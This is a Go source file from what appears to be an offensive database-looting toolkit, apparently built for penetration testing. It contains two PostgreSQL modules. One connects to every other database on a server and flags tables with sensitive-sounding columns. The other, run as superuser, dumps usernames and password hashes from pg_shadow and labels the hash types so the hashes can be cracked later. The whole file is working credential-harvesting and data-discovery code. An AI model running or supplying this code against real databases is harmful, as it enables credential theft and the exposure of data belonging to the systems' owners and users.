package postgres

import (
	"context"
	"database/sql"
	"fmt"
	"strings"
	"time"

	"github.com/redr0se3/rosies-mousekatoolkit/dbloot/internal/credstore"
	"github.com/redr0se3/rosies-mousekatoolkit/dbloot/internal/dbconn"
	"github.com/redr0se3/rosies-mousekatoolkit/dbloot/internal/module"
	"github.com/redr0se3/rosies-mousekatoolkit/dbloot/internal/modules/shared"
	"github.com/redr0se3/rosies-mousekatoolkit/dbloot/internal/state"
)

// LootSweep runs the shared loot-pattern walk over
// information_schema.columns, "across every database and schema." A
// single connection's information_schema already covers every schema
// in the database it's connected to; reaching every *database* needs a
// separate connection per database (PostgreSQL has no cross-database
// query the way MySQL/MSSQL address another database by name within
// one connection) — see dbconn.OpenPostgresDatabase.
type LootSweep struct{}

func (LootSweep) Name() string { return "postgres.loot_sweep" }

func (LootSweep) Check(rc *module.RunContext, db *state.DBState) (*state.Finding, error) {
	var currentDB string
	if err := rc.Conn.QueryRowScan(rc.Ctx, []any{&currentDB}, "SELECT current_database()"); err != nil {
		return nil, err
	}

	keywords := rc.File.LootKeywords()
	timeout := time.Duration(rc.Timing.QueryTimeoutSeconds) * time.Second
	if err := sweepColumns(rc.Ctx, db, rc.Conn.DB, currentDB, keywords, timeout); err != nil {
		rc.Log.Warnf("postgres.loot_sweep: sweeping %s failed: %v", currentDB, err)
	}

	databases, err := queryOtherDatabases(rc, currentDB)
	if err != nil {
		rc.Log.Infof("postgres.loot_sweep: could not list other databases (pg_database not reachable): %v", err)
		return nil, nil
	}

	connectTimeout := time.Duration(rc.Timing.ConnectTimeoutSeconds) * time.Second
	for _, name := range databases {
		otherDB, openErr := dbconn.OpenPostgresDatabase(rc.Config, name, connectTimeout)
		if openErr != nil {
			rc.Log.Infof("postgres.loot_sweep: could not connect to database %s: %v", name, openErr)
			continue
		}
		if err := sweepColumns(rc.Ctx, db, otherDB, name, keywords, timeout); err != nil {
			rc.Log.Warnf("postgres.loot_sweep: sweeping %s failed: %v", name, err)
		}
		otherDB.Close()
	}
	return nil, nil
}

func queryOtherDatabases(rc *module.RunContext, exclude string) ([]string, error) {
	rows, cancel, err := rc.Conn.Query(rc.Ctx,
		"SELECT datname FROM pg_database WHERE datistemplate = false AND datname != $1 AND datallowconn", exclude)
	if err != nil {
		return nil, err
	}
	defer cancel()
	defer rows.Close()

	var names []string
	for rows.Next() {
		var n string
		if err := rows.Scan(&n); err != nil {
			return names, err
		}
		names = append(names, n)
	}
	return names, rows.Err()
}

// sweepColumns walks information_schema.columns on conn (which may be
// the already-open main connection or a short-lived per-database one
// opened just for this sweep) and records a Finding per table with a
// keyword-matching column.
func sweepColumns(ctx context.Context, db *state.DBState, conn *sql.DB, dbname string, keywords []string, timeout time.Duration) error {
	queryCtx, cancel := context.WithTimeout(ctx, timeout)
	defer cancel()

	rows, err := conn.QueryContext(queryCtx, `
		SELECT table_schema, table_name, column_name FROM information_schema.columns
		WHERE table_schema NOT IN ('pg_catalog', 'information_schema')
		ORDER BY table_schema, table_name`)
	if err != nil {
		return fmt.Errorf("query timed out or failed after %s: %w", timeout, err)
	}
	defer rows.Close()

	var curSchema, curTable string
	var curCols []string
	flush := func() {
		if curTable == "" {
			return
		}
		matched := shared.MatchLootColumns(curCols, keywords)
		if len(matched) == 0 {
			return
		}
		db.AddFinding(state.Finding{
			Type:     state.TypePGLootMatch,
			Severity: "medium",
			Module:   LootSweep{}.Name(),
			Details: map[string]string{
				"database":     dbname,
				"schema":       curSchema,
				"table":        curTable,
				"columns":      strings.Join(matched, ", "),
				"column_count": fmt.Sprintf("%d", len(matched)),
			},
		})
	}

	for rows.Next() {
		var schema, table, col string
		if err := rows.Scan(&schema, &table, &col); err != nil {
			return err
		}
		if schema != curSchema || table != curTable {
			flush()
			curSchema, curTable, curCols = schema, table, nil
		}
		curCols = append(curCols, col)
	}
	flush()
	return rows.Err()
}

// HashDump dumps pg_authid/pg_shadow password hashes when superuser —
// "the hash type is recorded in the finding since SCRAM changes the
// cracking approach." pg_shadow is readable by superuser directly;
// pg_authid requires it too, and carries the same rolpassword column
// under a name that makes the "system catalog, superuser-only" framing
// a little more obvious — either works, this queries pg_shadow since
// it's the conventional target.
type HashDump struct{}

func (HashDump) Name() string { return "postgres.hash_dump" }

func (HashDump) Check(rc *module.RunContext, db *state.DBState) (*state.Finding, error) {
	if db.Snapshot().PrivilegeLevel != "superuser" {
		return nil, nil
	}

	rows, cancel, err := rc.Conn.Query(rc.Ctx, "SELECT usename, passwd FROM pg_shadow WHERE passwd IS NOT NULL")
	if err != nil {
		rc.Log.Infof("postgres.hash_dump: pg_shadow not reachable: %v", err)
		return nil, nil
	}
	defer cancel()
	defer rows.Close()

	count := 0
	var hashType string
	for rows.Next() {
		var user, hash string
		if err := rows.Scan(&user, &hash); err != nil {
			return nil, err
		}
		if hash == "" {
			continue
		}
		count++
		hashType = classifyPostgresHash(hash)
		rc.Creds.Add(credstore.Credential{
			Engine:   "postgres",
			Username: user,
			Hash:     hash,
			HashType: hashType,
			Source:   "hash_crack",
		})
	}
	if err := rows.Err(); err != nil {
		return nil, err
	}
	if count == 0 {
		return nil, nil
	}

	return &state.Finding{
		Type:     state.TypePGHashDump,
		Severity: "high",
		Module:   HashDump{}.Name(),
		Details: map[string]string{
			"count":     fmt.Sprintf("%d", count),
			"hash_type": hashType,
			"source":    "pg_shadow",
		},
	}, nil
}

func classifyPostgresHash(hash string) string {
	switch {
	case strings.HasPrefix(hash, "SCRAM-SHA-256$"):
		return "scram-sha-256"
	case strings.HasPrefix(hash, "md5"):
		return "md5"
	default:
		return "unknown"
	}
}
